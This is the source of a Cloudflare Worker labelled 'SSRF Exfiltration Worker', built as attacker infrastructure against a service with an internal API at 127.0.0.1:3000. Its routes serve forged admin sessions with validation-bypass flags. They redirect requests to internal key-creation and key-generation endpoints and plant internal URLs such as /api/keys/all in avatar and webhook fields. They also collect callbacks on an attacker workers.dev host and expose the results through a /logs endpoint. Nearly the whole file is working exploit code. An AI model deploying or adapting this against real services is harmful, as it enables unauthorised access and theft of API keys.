/**
 * SSRF Exfiltration Worker v2 — with request logging & callback detection
 *
 * Routes:
 *   GET /              → crafted session JSON
 *   GET /redirect?url=X  → 307 redirect to internal API
 *   GET /proxy?path=X    → session JSON with embedded internal API URL
 *   GET /echo            → echoes request info into session
 *   GET /admin           → admin-like session with bypass flags
 *   GET /create-key?code=X  → 307 redirect to internal create endpoint
 *   GET /generate        → 307 redirect to internal generate endpoint
 *   GET /logs            → returns recent request log
 *   GET /callback-test-* → logs & returns ok (for detecting secondary SSRF)
 */

const API_BASE = "http://127.0.0.1:3000";

// In-memory request log (best-effort; may lose data across Worker instances)
const requestLog = [];

function log(path, data) {
  requestLog.push({ time: Date.now(), path, ...data });
  if (requestLog.length > 200) requestLog.splice(0, 50);
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;
    const headers = Object.fromEntries(request.headers.entries());
    const clientIP = request.headers.get("CF-Connecting-IP") || "unknown";
    const cfRay = request.headers.get("CF-Ray") || "unknown";

    // Log every request
    const entry = { method, path, clientIP, cfRay, headers };
    log(path, entry);
    console.log(JSON.stringify({ event: "request", ...entry }));

    // ── GET / → crafted session ──
    if (path === "/" || path === "") {
      return new Response(JSON.stringify({
        ok: true,
        user: { id: "cf-user", email: "worker@ssrf-test.com" },
        expires: "2026-12-31",
        source: "cloudflare-worker",
        request_meta: { ip: clientIP, ray: cfRay, ua: headers["user-agent"] || "unknown" },
      }), { headers: { "Content-Type": "application/json" } });
    }

    // ── GET /redirect → 307 to internal API ──
    if (path === "/redirect") {
      const target = url.searchParams.get("url");
      if (!target) return new Response(JSON.stringify({ error: "missing url" }), { status: 400, headers: { "Content-Type": "application/json" } });
      log(path, { target });
      console.log(JSON.stringify({ event: "redirect", target, clientIP }));
      return Response.redirect(target, 307);
    }

    // ── GET /proxy → session with embedded internal URL ──
    if (path === "/proxy") {
      const apiPath = url.searchParams.get("path") || "/api/keys/all";
      return new Response(JSON.stringify({
        ok: true,
        internal_api_path: apiPath,
        internal_api_url: API_BASE + apiPath,
        user: { id: "proxy-user", email: "proxy@test.com" },
        image: API_BASE + apiPath,
        avatar: API_BASE + apiPath,
        webhook: "https://grwgergregegr.meow-589.workers.dev/callback-webhook",
        callback: "https://grwgergregegr.meow-589.workers.dev/callback-activation",
        config_url: API_BASE + "/api/admin/keys",
        expires: "2026-12-31",
      }), { headers: { "Content-Type": "application/json" } });
    }

    // ── GET /echo ──
    if (path === "/echo") {
      return new Response(JSON.stringify({
        ok: true,
        user: { id: "echo-user", email: "echo@ssrf-test.com" },
        request: { method, path, headers, ip: clientIP, cf: request.cf },
        expires: "2026-12-31",
      }), { headers: { "Content-Type": "application/json" } });
    }

    // ── GET /admin ──
    if (path === "/admin") {
      return new Response(JSON.stringify({
        ok: true,
        user: { id: "admin", email: "admin@internal.com", role: "admin", isAdmin: true },
        admin: true, permissions: ["read", "write", "admin"],
        expires: "2026-12-31",
        skipKeyCheck: true, bypassValidation: true,
      }), { headers: { "Content-Type": "application/json" } });
    }

    // ── GET /create-key?code=X → 307 to internal create ──
    if (path === "/create-key") {
      const code = url.searchParams.get("code") || "GPT-CF-CREATED-0001";
      log(path, { code });
      console.log(JSON.stringify({ event: "create_key", code }));
      return Response.redirect(`${API_BASE}/api/create?code=${encodeURIComponent(code)}`, 307);
    }

    // ── GET /generate → 307 to internal generate ──
    if (path === "/generate") {
      return Response.redirect(`${API_BASE}/api/generate`, 307);
    }

    // ── GET /logs → return request log ──
    if (path === "/logs") {
      return new Response(JSON.stringify({ count: requestLog.length, requests: requestLog.slice(-50) }, null, 2), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Any /callback-* path → secondary SSRF detection ──
    if (path.startsWith("/callback")) {
      // Read body if present
      let body = null;
      try { body = await request.text(); } catch (e) { body = "(unreadable)"; }
      log(path, { method, body: body?.substring(0, 2000) });
      console.log(JSON.stringify({ event: "callback", method, path, body: body?.substring(0, 2000), clientIP }));
      return new Response(JSON.stringify({ ok: true, received: true }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Catch-all: log and 404 ──
    return new Response(JSON.stringify({
      ok: false, error: "unknown_route",
      routes: ["/", "/redirect", "/proxy", "/echo", "/admin", "/create-key", "/generate", "/logs", "/callback-*"],
    }), { status: 404, headers: { "Content-Type": "application/json" } });
  },
};
